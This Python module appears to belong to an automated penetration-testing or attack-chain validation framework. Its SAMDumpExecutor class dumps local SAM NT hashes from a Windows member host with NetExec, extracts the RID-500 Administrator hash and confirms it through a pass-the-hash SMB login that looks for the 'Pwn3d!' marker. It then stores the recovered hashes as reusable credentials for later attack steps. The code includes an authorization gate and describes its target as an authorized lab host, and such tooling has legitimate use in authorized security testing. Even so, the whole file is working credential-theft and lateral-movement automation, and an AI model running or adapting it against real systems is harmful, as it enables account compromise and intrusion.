"""Recover member-host SAM hashes and verify the local Administrator credential."""
from __future__ import annotations

import re
import tempfile
from dataclasses import replace
from pathlib import Path

from .. import proof, states
from ..recommend import ParamSpec, ParamValue, values
from .base import (CAP_NT_HASH, Capability, Credential, ExecutorContext, SecretReveal,
                   StepRecord, ValidationExecutor, redact_argv)
from .gmsa_read import _auth_argv


_SAM = re.compile(
    r"(?im)^.*?\b(?P<account>[\w.$-]+):(?P<rid>\d+):"
    r"[0-9a-f]{32}:(?P<hash>[0-9a-f]{32}):::"
)
_HOST_NAME = re.compile(r"(?im)^\s*SMB\s+\S+\s+445\s+(?P<name>[\w.$-]+)\s+")


def parse_sam(output: str) -> dict[str, tuple[int, str]]:
    """Return local account RID and NT hash; ignore NetExec status lines."""
    return {m["account"]: (int(m["rid"]), m["hash"].lower())
            for m in _SAM.finditer(output or "")}


class SAMDumpExecutor(ValidationExecutor):
    technique = "SAM-DUMP"
    technique_class = "credential_access"
    terminal_kind = "secret_recovered"
    recovers_credentials = True
    accepts_local_auth = True
    mutating = False
    verified_recipe = True  # an authorized lab member host: SAM read and local Administrator login
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.S_LOOTED_CREDS, states.S_NT_HASH_CREDS})
    recipe_ref = ("nxc smb <member> <admin auth> --sam; parse local SAM records; "
                  "verify the RID-500 hash with a separate local SMB admin login")

    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        return [ParamSpec(name="target_host", kind="target_host",
                          description="Member host whose local SAM is read.",
                          recommended=finding.host or "",
                          rationale="Use the selected member host.")]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict:
        return dict(ctx.config.resolve_target_identity(values(params)["target_host"]))

    def steps_preview(self, ctx, finding, params) -> list[str]:
        return ["nxc smb <target_host> <auth> --sam (local SAM read)",
                "nxc smb <target_host> --local-auth -u Administrator -H <private hash> "
                "(verify local admin)"]

    def chain_pre(self, ctx, finding) -> frozenset:
        host = finding.host or ""
        return (self.pre | frozenset({states.local_admin_for(host)})
                if host else self.pre)

    def chain_eff(self, ctx, finding) -> frozenset:
        host = self._params(ctx, finding)["target_host"].value
        return (self.eff | frozenset({states.local_admin_for(host)})
                if host else self.eff)

    def read_argv(self, ctx: ExecutorContext, host: str, *, dump: bool) -> list[str] | None:
        local_host = ctx.config.local_auth_host
        cap_host = (ctx.input_caps or {}).get("local_auth_host")
        if any(bound and bound.casefold().rstrip(".") != host.casefold().rstrip(".")
               for bound in (local_host, cap_host)):
            return None
        auth = _auth_argv(ctx)
        if auth is None:
            return None
        identity = ctx.config.resolve_target_identity(host)
        host_id = (identity.get("netbios") or identity.get("host_id")
                   or host.split(".", 1)[0]).casefold()
        realm = ctx.config.domain.split(".", 1)[0].casefold()
        if local_host or cap_host or realm == host_id:
            auth = ["--local-auth", *auth[2:]]
        return ["nxc", "smb", host, *auth, *(["--sam"] if dump else [])]

    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        host = values(params)["target_host"]
        gate = {"classifier": "not_required", "op": None}
        artifact = {
            "steps": [], "gate": gate,
            "mutation": {"applied": False,
                         "rollback": {"performed": False, "method": None, "verified": True}},
            "terminal_fact": None, "complete": False, "errors": [], "_reveal": [],
        }
        verdict = ctx.authorizer.authorize("sam_dump", {"target_host": host})
        if verdict == "denied":
            gate.update(classifier="denied", op="sam_dump")
            artifact["errors"].append("gate_denied:sam_dump")
            return artifact
        if verdict == "approved":
            gate.update(classifier="approved", op="sam_dump")
        argv = self.read_argv(ctx, host, dump=True)
        if argv is None:
            bound_host = (ctx.input_caps or {}).get("local_auth_host") or ctx.config.local_auth_host
            artifact["errors"].append(
                "local_credential_host_mismatch" if bound_host
                and bound_host.casefold().rstrip(".") != host.casefold().rstrip(".")
                else "missing_auth")
            return artifact
        # NetExec writes SAM records and its credential database beneath NXC_PATH.
        # Keep both tool calls private to this invocation. The runner must stop
        # each child before returning, so cleanup follows completion or timeout.
        output_dir = Path(ctx.output_dir)
        output_dir.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(prefix=".nxc-sam-", dir=output_dir) as nxc_path:
            run_env = {**(ctx.env or {}), "NXC_PATH": nxc_path}
            result = ctx.runner.run(
                argv, env=run_env,
                timeout=ctx.config.tool_timeout_s)
            clean = result.returncode == 0 and not result.error and not result.timed_out
            records = parse_sam((result.stdout or "") + "\n" + (result.stderr or "")) if clean else {}
            admin = next(((name, hash_value) for name, (rid, hash_value) in records.items()
                          if rid == 500), None)
            auth = None
            if admin:
                name, nt_hash = admin
                check = ["nxc", "smb", host, "--local-auth", "-u", name, "-H", nt_hash]
                auth = ctx.runner.run(check, env=run_env,
                                      timeout=ctx.config.tool_timeout_s)
        artifact["steps"].append(StepRecord(
            name="local_sam_read", ok=bool(records), argv_display=redact_argv(argv),
            returncode=result.returncode,
            note=f"{len(records)} local account hash(es) recovered").as_step())
        identity = ctx.config.resolve_target_identity(host)
        output = (result.stdout or "") + "\n" + (result.stderr or "")
        observed_host = _HOST_NAME.search(output)
        local_realm = (observed_host["name"] if observed_host else
                       identity.get("netbios") or host.split(".", 1)[0])
        for account, (rid, nt_hash) in sorted(records.items()):
            artifact["_reveal"].append(SecretReveal(
                self.technique, "nt_hash", f"{local_realm}\\{account}", nt_hash,
                auth_scope="local", auth_host=host))
        verified = False
        if admin and auth is not None:
            name, nt_hash = admin
            marker = re.compile(r"\[\+\].*?\\" + re.escape(name)
                                + r"\b.*?\(Pwn3d!\)", re.I)
            verified = (auth.returncode == 0 and not auth.error and not auth.timed_out
                        and bool(marker.search(auth.stdout or "")))
            artifact["steps"].append(StepRecord(
                name="local_admin_hash_login", ok=verified,
                argv_display=redact_argv(check), returncode=auth.returncode,
                note="local Administrator SMB admin login confirmed" if verified
                     else "local Administrator login not confirmed").as_step())
        artifact["_verified_admin"] = admin[0] if verified else ""
        artifact["_local_realm"] = local_realm
        artifact["_host"] = host
        artifact["complete"] = bool(records)
        artifact["terminal_fact"] = proof.build_terminal_fact(
            self.terminal_kind, ok=bool(records),
            predicate=f"read local SAM account hashes from {host}",
            proof_token=proof.proof_token(self.technique, ctx.config.domain, host,
                                          "sam_records" if records else "none"),
            extra={"account_count": len(records), "local_admin_verified": verified})
        if not records:
            artifact["errors"].append("sam_hash_not_recovered")
        return artifact

    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def produced(self, ctx, finding, params, artifact) -> list[Capability]:
        products = super().produced(ctx, finding, params, artifact)
        verified = artifact.get("_verified_admin")
        products = [replace(cap, auth_usable=cap.principal.endswith("\\" + verified))
                    if hasattr(cap, "auth_usable") else cap for cap in products]
        if verified:
            admin = next((cap for cap in products
                          if cap.principal.endswith("\\" + verified)
                          and cap.channel == CAP_NT_HASH
                          and cap.secret_type == "nthash"), None)
            if admin:
                products.append(Capability(
                    state=states.S_NT_HASH_CREDS, channel=CAP_NT_HASH,
                    value=admin.value, principal=admin.principal, domain=admin.domain,
                    source_technique=self.technique))
                products.append(Capability(
                    state=states.S_LOOTED_CREDS, channel=CAP_NT_HASH,
                    value=admin.value, principal=admin.principal, domain=admin.domain,
                    source_technique=self.technique))
                products.append(Credential(
                    state=states.local_admin_for(artifact["_host"]), channel=CAP_NT_HASH,
                    value=admin.value, principal=admin.principal, domain=admin.domain,
                    secret_type="nthash", source_technique=self.technique,
                    auth_scope="local", auth_host=artifact["_host"]))
        return products
